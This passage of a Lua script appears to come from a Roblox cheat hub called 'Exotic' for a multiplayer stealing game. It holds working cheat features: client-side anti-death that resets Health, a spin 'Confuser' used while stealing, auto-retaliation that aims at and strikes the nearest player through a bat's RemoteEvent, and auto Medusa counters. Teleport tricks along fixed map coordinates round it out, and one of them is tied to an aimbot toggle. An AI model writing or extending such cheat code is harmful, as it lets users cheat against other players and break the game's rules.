		Instance.new("UICorner", vmSearch).CornerRadius = UDim.new(0, 9)
		Instance.new("UIPadding", vmSearch).PaddingLeft = UDim.new(0, 10)
		vmSearchStroke = Instance.new("UIStroke", vmSearch)
		vmSearchStroke.Transparency = 0.65
		vmSearchStroke.Thickness = 1
		local list = Instance.new("ScrollingFrame")
		list.Position = UDim2.new(0, 10, 0, 210)
		list.Size = UDim2.new(0, W - 20, 0, H - 210 - 8)
		list.BackgroundTransparency = 1
		list.BorderSizePixel = 0
		list.ScrollBarThickness = 2
		list.ScrollBarImageTransparency = 0.3
		list.CanvasSize = UDim2.new(0, 0, 0, 0)
		list.AutomaticCanvasSize = Enum.AutomaticSize.Y
		list.ZIndex = 3
		list.Parent = main
		vmList = list
		local layout = Instance.new("UIListLayout")
		layout.Padding = UDim.new(0, 3)
		layout.SortOrder = Enum.SortOrder.LayoutOrder
		layout.Parent = list
		local pad = Instance.new("UIPadding")
		pad.PaddingRight = UDim.new(0, 5)
		pad.Parent = list
		vmRows = {}
		for i, opt in ipairs(VM_TRACKS) do
			local row = Instance.new("TextButton")
			row.Name = "Track" .. i
			row.Size = UDim2.new(1, 0, 0, 28)
			row.LayoutOrder = i
			row.BackgroundColor3 = VM_ROW
			row.BackgroundTransparency = 0.45
			row.BorderSizePixel = 0
			row.Text = ""
			row.AutoButtonColor = false
			row.ZIndex = 4
			Instance.new("UICorner", row).CornerRadius = UDim.new(0, 9)
			row.Parent = list
			local idxL = vmLabel(row, 0, 0, 26, 28, string.format("%02d", i), 9, Enum.Font.FredokaOne, VM_MUTED, Enum.TextXAlignment.Center)
			local nameL = vmLabel(row, 30, 2, UDim.new(1, -36), 14, opt.name, 10, Enum.Font.FredokaOne, VM_TEXT)
			local artL = vmLabel(row, 30, 15, UDim.new(1, -36), 11, opt.artist or "", 8, Enum.Font.FredokaOne, VM_MUTED)
			row.MouseButton1Click:Connect(function() vmPlay(i) end)
			vmRows[i] = {btn = row, idx = idxL, name = nameL, artist = artL, hay = string.lower((opt.name or "") .. " " .. (opt.artist or ""))}
		end
		vmSearch:GetPropertyChangedSignal("Text"):Connect(function()
			local q = string.lower(vmSearch.Text or "")
			for _, r in ipairs(vmRows) do
				r.btn.Visible = (q == "") or (string.find(r.hay, q, 1, true) ~= nil)
			end
			list.CanvasPosition = Vector2.new(0, 0)
		end)
		vmRefresh()
		task.spawn(function()
			local n = 0
			while gui.Parent do
				task.wait(0.15)
				n = n + 1
				pcall(vmTick)
				if n % 2 == 0 then pcall(vmSyncTheme) end
			end
		end)
	end
	local function vmToggle()
		vmBuild()
		vmGui.Enabled = not vmGui.Enabled
		if vmGui.Enabled then vmRefresh() end
	end
	_G.__ExoticOpenMusicPanel = vmToggle
	if _G.__ExoticMusicPanelOpen == true then
		task.defer(function()
			pcall(function()
				vmBuild()
				if vmGui and not vmGui.Enabled then vmGui.Enabled = true; vmRefresh() end
			end)
		end)
	end
	if type(_G.__ExoticGuiPositionResetters) == "table" then
		_G.__ExoticGuiPositionResetters.MusicPanel = function()
			if vmMain and vmMain.Parent then
				vmMain.Position = UDim2.new(0.5, -math.floor(vmMain.AbsoluteSize.X / 2), 0.5, -math.floor(vmMain.AbsoluteSize.Y / 2))
			end
		end
	end
	if type(_G.__ExoticTrackStopper) == "function" then
		pcall(_G.__ExoticTrackStopper, function()
			vmStop()
			for _, c in ipairs(vmConns) do pcall(function() c:Disconnect() end) end
			vmConns = {}
			if vmGui then pcall(function() vmGui:Destroy() end) end
			vmGui = nil
			vmMain = nil
		end)
	end
	end
	do
	local confSpinConn = nil
	local confAngle = 0
	local confActive = false
	local confAlive = true
	local confAntiDieOn = false
	local confAntiDieConns = {}
	local confCharAddedConn = nil
	local confAntiDieHeartbeat = nil
	local function confClearChar(char, restore)
		local entry = confAntiDieConns[char]
		if entry then
			for _, c in ipairs({ entry.healthConn, entry.diedConn, entry.cleanupConn }) do
				if c then pcall(function() c:Disconnect() end) end
			end
			confAntiDieConns[char] = nil
		end
		if restore and char and char.Parent then
			pcall(function()
				local hum = char:FindFirstChildOfClass("Humanoid")
				if hum then
					hum.BreakJointsOnDeath = true
					hum:SetStateEnabled(Enum.HumanoidStateType.Dead, true)
				end
			end)
		end
	end
	local function confApplyAntiDie(char)
		if not char or not char.Parent then return end
		local hum = char:FindFirstChildOfClass("Humanoid")
		if not hum then return end
		confClearChar(char, false)
		hum.BreakJointsOnDeath = false
		hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
		local entry = { humanoid = hum }
		entry.healthConn = hum:GetPropertyChangedSignal("Health"):Connect(function()
			if confAntiDieOn and confAntiDieConns[char] == entry and hum.Health <= 0 then
				hum.Health = hum.MaxHealth
			end
		end)
		entry.diedConn = hum.Died:Connect(function()
			task.defer(function()
				if confAntiDieOn and confAntiDieConns[char] == entry and hum and hum.Parent then
					hum.BreakJointsOnDeath = false
					hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
					hum.Health = hum.MaxHealth
				end
			end)
		end)
		entry.cleanupConn = char.AncestryChanged:Connect(function()
			if not char.Parent then confClearChar(char, false) end
		end)
		confAntiDieConns[char] = entry
	end
	local function confSetAntiDie(enabled)
		enabled = enabled == true
		if enabled == confAntiDieOn then return end
		confAntiDieOn = enabled
		local lp = game:GetService("Players").LocalPlayer
		if enabled then
			if not confCharAddedConn then
				confCharAddedConn = lp.CharacterAdded:Connect(function(char)
					task.wait(0.2)
					if confAntiDieOn and char and char.Parent then confApplyAntiDie(char) end
				end)
			end
			local char = lp.Character
			if char and char.Parent and not confAntiDieConns[char] then confApplyAntiDie(char) end
			if not confAntiDieHeartbeat then
				confAntiDieHeartbeat = game:GetService("RunService").Heartbeat:Connect(function()
					if not confAntiDieOn then return end
					local c = lp.Character
					local hum = c and c.Parent and c:FindFirstChildOfClass("Humanoid")
					if not hum then return end
					local entry = confAntiDieConns[c]
					if not entry or entry.humanoid ~= hum then confApplyAntiDie(c) end
					if hum.BreakJointsOnDeath then hum.BreakJointsOnDeath = false end
					if hum:GetStateEnabled(Enum.HumanoidStateType.Dead) then
						hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
					end
					if hum.Health <= 0 then hum.Health = hum.MaxHealth end
				end)
			end
		else
			if confAntiDieHeartbeat then confAntiDieHeartbeat:Disconnect(); confAntiDieHeartbeat = nil end
			for char in pairs(confAntiDieConns) do confClearChar(char, true) end
		end
	end
	local function confStopSpin()
		if confSpinConn then confSpinConn:Disconnect(); confSpinConn = nil end
		local char = game:GetService("Players").LocalPlayer.Character
		if char then
			local hum = char:FindFirstChildOfClass("Humanoid")
			if hum then pcall(function() hum.AutoRotate = true end) end
			local root = char:FindFirstChild("HumanoidRootPart")
			if root then pcall(function() root.AssemblyAngularVelocity = Vector3.zero end) end
		end
	end
	local function confStartSpin()
		if confSpinConn then return end
		confAngle = 0
		confSpinConn = game:GetService("RunService").Heartbeat:Connect(function(dt)
			local char = game:GetService("Players").LocalPlayer.Character
			if not char then return end
			local root = char:FindFirstChild("HumanoidRootPart")
			if not root then return end
			local hum = char:FindFirstChildOfClass("Humanoid")
			if hum then pcall(function() hum.AutoRotate = false end) end
			local speed = math.max(0, tonumber(_G.__ExoticConfuserSpeed) or 50)
			confAngle = (confAngle + speed * dt * 60) % 360
			root.CFrame = CFrame.new(root.Position) * CFrame.Angles(0, math.rad(confAngle), 0)
			root.AssemblyAngularVelocity = Vector3.zero
		end)
	end
	local function confIsStealing()
		local char = game:GetService("Players").LocalPlayer.Character
		return game:GetService("Players").LocalPlayer:GetAttribute("Stealing") == true
			or (char ~= nil and char:GetAttribute("Stealing") == true)
	end
	local function confApply(on)
		if on == confActive then return end
		confActive = on
		if on then
			confStartSpin()
			confSetAntiDie(true)
		else
			confStopSpin()
			confSetAntiDie(false)
		end
	end
	local function confRefresh()
		if not confAlive then return end
		local want = toggleStates["Confuser"] == true
			or (toggleStates["Confuser On Steal"] == true and confIsStealing())
		confApply(want)
	end
	_G.__ExoticConfuserRefresh = confRefresh
	FeaturePostToggle["Confuser"] = function() confRefresh() end
	FeaturePostToggle["Confuser On Steal"] = function() confRefresh() end
	task.spawn(function()
		while confAlive do
			task.wait(0.15)
			if toggleStates["Confuser On Steal"] == true then confRefresh() end
		end
	end)
	_G.__ExoticTrackStopper(function()
		confAlive = false
		confApply(false)
	end)
	if toggleStates["Confuser"] == true or toggleStates["Confuser On Steal"] == true then
		task.defer(confRefresh)
	end
	end
	do
	local counterConn  = nil
	local wasRagdolled = false
	local function getBat()
	local char = Player.Character
	if not char then return nil end
	local equipped = char:FindFirstChildOfClass("Tool")
	if equipped and equipped.Name:lower():find("bat") then return equipped end
	local bp = Player:FindFirstChild("Backpack")
	if bp then
	local hum = char:FindFirstChildOfClass("Humanoid")
	for _, t in ipairs(bp:GetChildren()) do
	if t:IsA("Tool") and t.Name:lower():find("bat") then
	if hum then pcall(function() hum:EquipTool(t) end) end
	return char:FindFirstChild(t.Name) or t
	end
	end
	end
	return nil
	end
	local function getClosest(hrp)
	local best, bestDist = nil, math.huge
	for _, p in ipairs(Players:GetPlayers()) do
	if p ~= Player and p.Character then
	local r = p.Character:FindFirstChild("HumanoidRootPart")
	local targetHumanoid = p.Character:FindFirstChildOfClass("Humanoid")
	if r and targetHumanoid and targetHumanoid.Health > 0 then
	local d = (hrp.Position - r.Position).Magnitude
	if d < bestDist then bestDist = d; best = r end
	end
	end
	end
	return best, bestDist
	end
	local function onRagdoll(hrp)
	if ragdollCounterPaused or not toggleStates["Ragdoll Counter"] then return end
	local char = Player.Character
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	local root = char and char:FindFirstChild("HumanoidRootPart")
	if not char or not hum or not root or hum.Health <= 0 then return end
	local targetRoot, distance = getClosest(root)
	if targetRoot and distance <= 4 then
		local lookPosition = Vector3.new(targetRoot.Position.X, root.Position.Y, targetRoot.Position.Z)
		if (lookPosition - root.Position).Magnitude > 0.01 then
			pcall(function()
				hum.AutoRotate = false
				root.CFrame = CFrame.lookAt(root.Position, lookPosition)
			end)
		end
	end
	local bat = getBat()
	if bat then
	pcall(function() bat:Activate() end)
	local remote = bat:FindFirstChildWhichIsA("RemoteEvent", true)
	if remote then pcall(function() remote:FireServer() end) end
	end
	task.defer(function()
	if hum.Parent then hum.AutoRotate = true end
	end)
	end
	local function startRagdollCounter()
	if counterConn then return end
	local char = Player.Character
	if not char then return end
	local hum = char:FindFirstChildOfClass("Humanoid")
	local hrp = char:FindFirstChild("HumanoidRootPart")
	if not hum or not hrp then return end
	counterConn = {}
	do
	local ok, con = pcall(function()
	return hum.StateChanged:Connect(function(_, newState)
	if ragdollCounterPaused or not toggleStates["Ragdoll Counter"] then return end
	local isRag = (newState == Enum.HumanoidStateType.Physics or newState == Enum.HumanoidStateType.Ragdoll or newState == Enum.HumanoidStateType.FallingDown)
	if isRag and not wasRagdolled then wasRagdolled = true; pcall(function() onRagdoll(hrp) end)
	elseif not isRag and wasRagdolled then wasRagdolled = false end
	end)
	end)
	if ok and con then table.insert(counterConn, con) end
	end
	do
	local ok, con = pcall(function()
	return hum:GetPropertyChangedSignal("PlatformStand"):Connect(function()
	if ragdollCounterPaused or not toggleStates["Ragdoll Counter"] then return end
	if hum.PlatformStand and not wasRagdolled then
	wasRagdolled = true
	pcall(function() onRagdoll(hrp) end)
	elseif not hum.PlatformStand then
	wasRagdolled = false
	end
	end)
	end)
	if ok and con then table.insert(counterConn, con) end
	end
	end
	local function stopRagdollCounter()
	if counterConn then
	for _, c in ipairs(counterConn) do pcall(function() c:Disconnect() end) end
	counterConn = nil
	end
	wasRagdolled = false
	end
	FeaturePostToggle["Ragdoll Counter"] = function(active)
	if active then startRagdollCounter() else stopRagdollCounter() end
	end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function()
	task.wait(0.5); wasRagdolled = false
	if toggleStates["Ragdoll Counter"] then
	stopRagdollCounter()
	startRagdollCounter()
	end
	end))
	if toggleStates["Ragdoll Counter"] then startRagdollCounter() end
	end
	do
	local MEDUSA_COOLDOWN = 25
	local medusaDebounce = false
	local medusaLastUsed = 0
	_G.__ExoticIsMedusaHit = function() return medusaLastUsed > 0 and (tick() - medusaLastUsed) <= 4 end
	local medusaCounterEnabled = false
	local medusaConns = {}
	local function findMedusa()
	local char = Player.Character
	if not char then return nil end
	for _, t in ipairs(char:GetChildren()) do
	if t:IsA("Tool") and (t.Name:lower():find("medusa") or t.Name:lower():find("head") or t.Name:lower():find("stone")) then
	return t
	end
	end
	local bp = Player:FindFirstChild("Backpack")
	if bp then
	for _, t in ipairs(bp:GetChildren()) do
	if t:IsA("Tool") and (t.Name:lower():find("medusa") or t.Name:lower():find("head") or t.Name:lower():find("stone")) then
	return t
	end
	end
	end
	return nil
	end
	local function useMedusa()
	if not medusaCounterEnabled then return end
	if medusaDebounce then return end
	if tick() - medusaLastUsed < MEDUSA_COOLDOWN then return end
	local char = Player.Character
	if not char then return end
	medusaDebounce = true
	local med = findMedusa()
	if not med then
	medusaDebounce = false
	return
	end
	if med.Parent ~= char then
	local hum = char:FindFirstChildOfClass("Humanoid")
	if hum then pcall(function() hum:EquipTool(med) end) end
	task.wait(0.05)
	end
	pcall(function() med:Activate() end)
	medusaLastUsed = tick()
	medusaDebounce = false
	end
	local function onAnchorChanged(part)
	return part:GetPropertyChangedSignal("Anchored"):Connect(function()
	if medusaCounterEnabled and part.Anchored and part.Transparency == 1 then
	useMedusa()
	end
	end)
	end
	local function setupMedusa(char)
	for _, c in pairs(medusaConns) do
	pcall(function() c:Disconnect() end)
	end
	medusaConns = {}
	if not char then return end
	for _, part in ipairs(char:GetDescendants()) do
	if part:IsA("BasePart") then
	table.insert(medusaConns, onAnchorChanged(part))
	end
	end
	table.insert(medusaConns, char.DescendantAdded:Connect(function(part)
	if part:IsA("BasePart") then
	table.insert(medusaConns, onAnchorChanged(part))
	end
	end))
	end
	local function startMedusaCounter()
	medusaCounterEnabled = true
	if Player.Character then
	setupMedusa(Player.Character)
	end
	end
local function stopMedusaCounter()
	medusaCounterEnabled = false
	for _, c in pairs(medusaConns) do
	pcall(function() c:Disconnect() end)
	end
medusaConns = {}
end
_G.__ExoticTrackStopper(stopMedusaCounter)
FeaturePostToggle["Medusa Counter"] = function(active)
if active then startMedusaCounter() else stopMedusaCounter() end
end
do
	local ignoreUntil = 0
	local medusaDelayConns = {}
	local charAddedConn = nil
	_G.__ExoticMedusaStealBlocked = function()
		return toggleStates["Medusa Steal Delay"] == true and tick() < ignoreUntil
	end
	_G.__ExoticMedusaHit = function()
		if toggleStates["Medusa Steal Delay"] ~= true then return false end
		ignoreUntil = tick() + 4.2
		return true
	end
	local function clearMedusaDelayHooks()
		for _, c in ipairs(medusaDelayConns) do pcall(function() c:Disconnect() end) end
		table.clear(medusaDelayConns)
	end
	local function hookCharForMedusaDelay(char)
		if not char then return end
		local function watch(part)
			if not part:IsA("BasePart") then return end
			local c = part:GetPropertyChangedSignal("Anchored"):Connect(function()
				if toggleStates["Medusa Steal Delay"] ~= true then return end
				if part.Anchored then pcall(_G.__ExoticMedusaHit) end
			end)
			table.insert(medusaDelayConns, c)
		end
		table.insert(medusaDelayConns, char.DescendantAdded:Connect(watch))
		for _, part in ipairs(char:GetDescendants()) do watch(part) end
	end
	local function startMedusaStealDelay()
		clearMedusaDelayHooks()
		if charAddedConn then pcall(function() charAddedConn:Disconnect() end) charAddedConn = nil end
		hookCharForMedusaDelay(Player.Character)
		charAddedConn = Player.CharacterAdded:Connect(function(ch)
			task.wait(0.25)
			if toggleStates["Medusa Steal Delay"] then
				clearMedusaDelayHooks()
				hookCharForMedusaDelay(ch)
			end
		end)
		if _G.__ExoticTrackConn then _G.__ExoticTrackConn(charAddedConn) end
	end
	local function stopMedusaStealDelay()
		clearMedusaDelayHooks()
		if charAddedConn then pcall(function() charAddedConn:Disconnect() end) charAddedConn = nil end
		ignoreUntil = 0
	end
	_G.__ExoticTrackStopper(stopMedusaStealDelay)
	FeaturePostToggle["Medusa Steal Delay"] = function(active)
		if active then startMedusaStealDelay() else stopMedusaStealDelay() end
	end
	if toggleStates["Medusa Steal Delay"] then task.defer(startMedusaStealDelay) end
end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(newChar)
	task.wait(0.5)
	if medusaCounterEnabled then
	setupMedusa(newChar)
	end
	end))
if toggleStates["Medusa Counter"] then
	startMedusaCounter()
	end
	end
	do
		local MAP_BOUNDS = {MinX = -535.7, MaxX = -422.0, MinY = -7.9, MaxY = 115.0, MinZ = -72.0, MaxZ = 193.3}
		local WINDOW, TP_TOTAL, TP_DELTA_Y = 0.07, 150, 100
		local WALK_CLEAR, STEP_MAX = 15, 50
		local antiVoid = {
			enabled = false, conn = nil, sampleAccumulator = 0, rescueAccumulator = 0,
			players = setmetatable({}, {__mode = "k"}),
			lastSafePosition = nil, spawnOrigin = nil,
		}
		local function withinSafeBounds(position)
			return typeof(position) == "Vector3"
				and position.X >= MAP_BOUNDS.MinX and position.X <= MAP_BOUNDS.MaxX
				and position.Y >= MAP_BOUNDS.MinY and position.Y <= MAP_BOUNDS.MaxY
				and position.Z >= MAP_BOUNDS.MinZ and position.Z <= MAP_BOUNDS.MaxZ
			end
		local function newPlayerRecord(character)
			return {character = character, history = {}, isOut = false, ghostPosition = nil, ghostCFrame = nil, lastPosition = nil, walked = 0}
		end
		local function getRecord(player, character)
			local record = antiVoid.players[player]
			if not record or record.character ~= character then
				record = newPlayerRecord(character)
				antiVoid.players[player] = record
			end
			return record
		end
		local function getAntiVoidPosition(player, rawPosition)
			if not antiVoid.enabled or not player then return rawPosition, false end
			local record = antiVoid.players[player]
			if record and record.isOut and record.ghostPosition then return record.ghostPosition, true end
			return rawPosition, false
		end
		_G.__ExoticAntiVoidPositionForPlayer = getAntiVoidPosition
		local function updateLocalRescue(dt)
			antiVoid.rescueAccumulator += dt or 0
			if antiVoid.rescueAccumulator < 0.1 then return end
			antiVoid.rescueAccumulator = 0
			local character = Player.Character
			local root = character and character:FindFirstChild("HumanoidRootPart")
			local humanoid = character and character:FindFirstChildOfClass("Humanoid")
			if not root or not humanoid or humanoid.Health <= 0 then return end
			local position = root.Position
			if not antiVoid.spawnOrigin and withinSafeBounds(position) then antiVoid.spawnOrigin = position end
			if humanoid.FloorMaterial ~= Enum.Material.Air and withinSafeBounds(position) then
				antiVoid.lastSafePosition = position
			end
			if withinSafeBounds(position) then return end
			local destination = antiVoid.lastSafePosition or antiVoid.spawnOrigin
			if destination and withinSafeBounds(destination) then
				pcall(function()
					root.AssemblyLinearVelocity = Vector3.zero
					root.AssemblyAngularVelocity = Vector3.zero
					root.CFrame = CFrame.new(destination + Vector3.new(0, 3, 0))
				end)
			end
		end
		local function sampleOtherPlayers()
			local now = os.clock()
			for _, otherPlayer in ipairs(Players:GetPlayers()) do
				if otherPlayer ~= Player then
					local character = otherPlayer.Character
					local root = character and character:FindFirstChild("HumanoidRootPart")
					local humanoid = character and character:FindFirstChildOfClass("Humanoid")
					if root and humanoid and humanoid.Health > 0 then
						local record = getRecord(otherPlayer, character)
						local currentCFrame, currentPosition = root.CFrame, root.Position
						if record.isOut then
							if record.lastPosition then
								local delta = currentPosition - record.lastPosition
								local horizontal = Vector3.new(delta.X, 0, delta.Z).Magnitude
								if horizontal < STEP_MAX and withinSafeBounds(currentPosition) then record.walked += horizontal end
							end
							record.lastPosition = currentPosition
							if record.walked >= WALK_CLEAR then
								record.isOut = false
								record.ghostPosition, record.ghostCFrame = currentPosition, currentCFrame
								record.history, record.walked = {}, 0
								record.lastPosition = nil
							end
						else
							record.lastPosition = currentPosition
							record.ghostPosition, record.ghostCFrame = currentPosition, currentCFrame
							table.insert(record.history, {time = now, cframe = currentCFrame})
							while #record.history > 0 and now - record.history[1].time > WINDOW do table.remove(record.history, 1) end
							local oldest = record.history[1]
							if oldest then
								local origin = oldest.cframe.Position
								local totalDistance = (currentPosition - origin).Magnitude
								local deltaY = math.abs(currentPosition.Y - origin.Y)
								if (totalDistance >= TP_TOTAL or deltaY >= TP_DELTA_Y) and withinSafeBounds(origin) then
									record.isOut = true
									record.ghostPosition, record.ghostCFrame = origin, oldest.cframe
									record.walked = 0
									record.lastPosition = currentPosition
									record.history = {}
								end
							end
						end
					else
						antiVoid.players[otherPlayer] = newPlayerRecord(character)
					end
				end
			end
		end
		local function startAntiVoid()
			if antiVoid.conn then return end
			antiVoid.enabled = true
			antiVoid.sampleAccumulator, antiVoid.rescueAccumulator = 0, 0
			antiVoid.conn = RunService.Heartbeat:Connect(function(dt)
				if not antiVoid.enabled or not toggleStates["Anti Void"] then return end
				updateLocalRescue(dt)
				antiVoid.sampleAccumulator += dt or 0
				if antiVoid.sampleAccumulator >= 0.05 then
					antiVoid.sampleAccumulator = 0
					sampleOtherPlayers()
				end
			end)
			_G.__ExoticTrackConn(antiVoid.conn)
		end
		local function stopAntiVoid()
			antiVoid.enabled = false
			if antiVoid.conn then pcall(function() antiVoid.conn:Disconnect() end); antiVoid.conn = nil end
			for _, record in pairs(antiVoid.players) do
				record.isOut = false
				record.history, record.walked, record.lastPosition = {}, 0, nil
			end
			antiVoid.lastSafePosition, antiVoid.spawnOrigin = nil, nil
		end
		FeaturePostToggle["Anti Void"] = function(active)
			toggleStates["Anti Void"] = false
			stopAntiVoid()
		end
		_G.__ExoticAntiVoid = {
			setEnabled = function(active)
				active = active == true
				toggleStates["Anti Void"] = active
				if active then startAntiVoid() else stopAntiVoid() end
				pcall(saveConfig)
			end,
			isEnabled = function() return antiVoid.enabled end,
			bounds = MAP_BOUNDS,
			posFor = getAntiVoidPosition,
			isOut = function(player) local record = antiVoid.players[player]; return record and record.isOut == true or false end,
			ghostOf = function(player) local record = antiVoid.players[player]; return record and record.ghostPosition or nil end,
		}
		_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function()
			antiVoid.lastSafePosition, antiVoid.spawnOrigin = nil, nil
			antiVoid.rescueAccumulator = 0
		end))
		_G.__ExoticTrackStopper(stopAntiVoid)
		toggleStates["Anti Void"] = false
		stopAntiVoid()
	end
	do
		local lighting = game:GetService("Lighting")
		pcall(function()
			for _, effect in ipairs(lighting:GetChildren()) do
				if effect:IsA("BlurEffect") and (effect.Name == "ExoticHubMotionBlur" or effect.Name == "AmbitiousMotionBlur") then
					effect.Size = 0
					effect.Enabled = false
					effect:Destroy()
				end
			end
		end)
		toggleStates["Motion Blur"] = false
		FeatureToggles["Motion Blur"] = nil
		FeaturePostToggle["Motion Blur"] = nil
		toggleVisualUpdaters["Motion Blur"] = nil
	end
	do
		local ragdollTP = {
			enabled = false, connections = {}, generation = 0, wasDown = false, busy = false,
		}
		local RAGDOLL_TP_CFG = {
			BLOCK = 1.15, PIVOT = 1.25, STEP = 0.095,
			R = {{x = -461.00, z = 62.58}, {x = -459.24, z = -11.13}, {x = -484.88, z = 24.08}},
			L = {{x = -461.00, z = 62.58}, {x = -468.65, z = 133.95}, {x = -484.88, z = 96.05}},
		}
		local function clearRagdollTPConnections()
			for _, connection in ipairs(ragdollTP.connections) do pcall(function() connection:Disconnect() end) end
			table.clear(ragdollTP.connections)
		end
		local function cancelRagdollTP()
			ragdollTP.generation += 1
			ragdollTP.busy = false
			_G.__ExoticRagdollTPBusy = false
		end
		local function enemyAlreadyDown()
			local character = Player.Character
			local root = character and character:FindFirstChild("HumanoidRootPart")
			if not root then return false end
			local nearestDistance = math.huge
			local nearestDown = false
			for _, otherPlayer in ipairs(Players:GetPlayers()) do
				local otherCharacter = otherPlayer ~= Player and otherPlayer.Character
				local otherRoot = otherCharacter and otherCharacter:FindFirstChild("HumanoidRootPart")
				local otherHumanoid = otherCharacter and otherCharacter:FindFirstChildOfClass("Humanoid")
				if otherRoot and otherHumanoid and otherHumanoid.Health > 0 then
					local distance = (root.Position - otherRoot.Position).Magnitude
					if distance < nearestDistance then
						nearestDistance = distance
						local state = otherHumanoid:GetState()
						nearestDown = state == Enum.HumanoidStateType.Physics or state == Enum.HumanoidStateType.Ragdoll
					end
				end
			end
			return nearestDown and nearestDistance <= 35
		end
		local function selectedRagdollSide()
			local side = _G.__ExoticForceAutoplaySide
			if side ~= "left" and side ~= "right" and type(_G.__ExoticGetAutoplaySide) == "function" then
				local ok, detected = pcall(_G.__ExoticGetAutoplaySide)
				if ok then side = detected end
			end
			if side == "left" then return "L" end
			if side == "right" then return "R" end
			return nil
		end
		local function runRagdollTP()
			local side = selectedRagdollSide()
			local points = side and RAGDOLL_TP_CFG[side]
			if not points then return end
			ragdollTP.generation += 1
			ragdollTP.wasDown = true
			local generation = ragdollTP.generation
			local character = Player.Character
			task.delay(RAGDOLL_TP_CFG.BLOCK, function()
				if generation ~= ragdollTP.generation or not ragdollTP.enabled or Player.Character ~= character then return end
				ragdollTP.busy = true
				_G.__ExoticRagdollTPBusy = true
				if type(_G["ExecuteTPDown"]) == "function" then pcall(_G["ExecuteTPDown"]) end
			end)
			task.delay(RAGDOLL_TP_CFG.PIVOT, function()
				if generation ~= ragdollTP.generation or not ragdollTP.enabled then return end
				if Player.Character ~= character or not character then cancelRagdollTP(); return end
				if not ragdollTP.busy then ragdollTP.busy = true; _G.__ExoticRagdollTPBusy = true end
				for _, point in ipairs(points) do
					if generation ~= ragdollTP.generation or Player.Character ~= character then return end
					pcall(function()
						local here = character:GetPivot().Position
						character:PivotTo(CFrame.new(point.x, here.Y, point.z))
					end)
					task.wait(RAGDOLL_TP_CFG.STEP)
				end
				if generation == ragdollTP.generation then
					ragdollTP.busy = false
					_G.__ExoticRagdollTPBusy = false
				end
			end)
		end
		local function isDownState(state)
			return state == Enum.HumanoidStateType.Physics or state == Enum.HumanoidStateType.Ragdoll
		end
		local function onLocalHumanoidState(humanoid, state)
			if not ragdollTP.enabled then return end
			local down = isDownState(state)
			if down and not ragdollTP.wasDown then
				ragdollTP.wasDown = true
				local alive = humanoid and humanoid.Health > 0
				local medusaHit = type(_G.__ExoticIsMedusaHit) == "function" and _G.__ExoticIsMedusaHit() or false
				if alive and not _G.__ExoticInstaResetBusy and not medusaHit and not enemyAlreadyDown() then runRagdollTP() end
			elseif not down then
				ragdollTP.wasDown = false
			end
		end
		local function bindRagdollTPCharacter(character)
			clearRagdollTPConnections()
			ragdollTP.wasDown = false
			local humanoid = character and (character:FindFirstChildOfClass("Humanoid") or character:WaitForChild("Humanoid", 5))
			if not humanoid then return end
			local state = humanoid:GetState()
			ragdollTP.wasDown = isDownState(state)
			table.insert(ragdollTP.connections, humanoid.StateChanged:Connect(function(_, newState) onLocalHumanoidState(humanoid, newState) end))
			table.insert(ragdollTP.connections, humanoid:GetPropertyChangedSignal("PlatformStand"):Connect(function()
				if humanoid.PlatformStand then onLocalHumanoidState(humanoid, humanoid:GetState()) end
			end))
		end
		local function stopRagdollTP()
			ragdollTP.enabled = false
			clearRagdollTPConnections()
			cancelRagdollTP()
		end
		local function startRagdollTP()
			ragdollTP.enabled = true
			if Player.Character then bindRagdollTPCharacter(Player.Character) end
		end
		FeaturePostToggle["Ragdoll TP"] = function(active)
			if active then startRagdollTP() else stopRagdollTP() end
		end
		_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(character)
			cancelRagdollTP()
				if ragdollTP.enabled then task.delay(0.5, function() if ragdollTP.enabled then bindRagdollTPCharacter(character) end end) end
		end))
		_G.__ExoticTrackStopper(stopRagdollTP)
		if toggleStates["Ragdoll TP"] then startRagdollTP() end
	end
	do
		local mirrorYTrack = {}
		local lastMirrorTpAt = 0
		local mirrorConn = nil
		local function mirrorTpActive()
			return toggleStates["Mirror TP"] == true and toggleStates["Aimbot"] == true
		end
		local function doMirrorSnap()
			local now = tick()
			if now - lastMirrorTpAt < 0.08 then return end
			lastMirrorTpAt = now
			local character = Player.Character
			local root = character and character:FindFirstChild("HumanoidRootPart")
			local hum = character and character:FindFirstChildOfClass("Humanoid")
			if not root or not hum or hum.Health <= 0 then return end
			local _, yRot, _ = root.CFrame:ToEulerAnglesYXZ()
			root.CFrame = CFrame.new(root.Position.X, -7, root.Position.Z) * CFrame.Angles(0, yRot, 0)
			root.Velocity = Vector3.zero
			pcall(function() root.AssemblyLinearVelocity = Vector3.zero end)
		end
		local function stopMirrorWatch()
			if mirrorConn then
				pcall(function() mirrorConn:Disconnect() end)
				mirrorConn = nil
			end
			table.clear(mirrorYTrack)
			_G._AdaptTPMirrorEnabled = false
		end
		local function startMirrorWatch()
			stopMirrorWatch()
			if not mirrorTpActive() then return end
			_G._AdaptTPMirrorEnabled = true
			local nextScan = 0
			mirrorConn = RunService.Heartbeat:Connect(function()
				if not mirrorTpActive() then
					stopMirrorWatch()
					return
				end
				local now = tick()
				if now < nextScan then return end
				nextScan = now + 0.1
				local character = Player.Character
				local myRoot = character and character:FindFirstChild("HumanoidRootPart")
				if not myRoot then return end
				for _, other in ipairs(Players:GetPlayers()) do
					if other ~= Player and other.Character then
						local theirRoot = other.Character:FindFirstChild("HumanoidRootPart")
						local theirHum = other.Character:FindFirstChildOfClass("Humanoid")
						if theirRoot and theirHum and theirHum.Health > 0 then
							local dx = theirRoot.Position.X - myRoot.Position.X
							local dz = theirRoot.Position.Z - myRoot.Position.Z
							if dx * dx + dz * dz <= 64 then
								local y = theirRoot.Position.Y
								local prevY = mirrorYTrack[other.UserId]
								if prevY and (prevY - y) >= 3 then
									pcall(doMirrorSnap)
									table.clear(mirrorYTrack)
									break
								end
								mirrorYTrack[other.UserId] = y
							else
								mirrorYTrack[other.UserId] = nil
							end
						end
					end
				end
			end)
			if _G.__ExoticTrackConn then _G.__ExoticTrackConn(mirrorConn) end
		end
		_G.__ExoticRefreshMirrorTP = function()
			if mirrorTpActive() then startMirrorWatch() else stopMirrorWatch() end
		end
		FeaturePostToggle["Mirror TP"] = function(active)
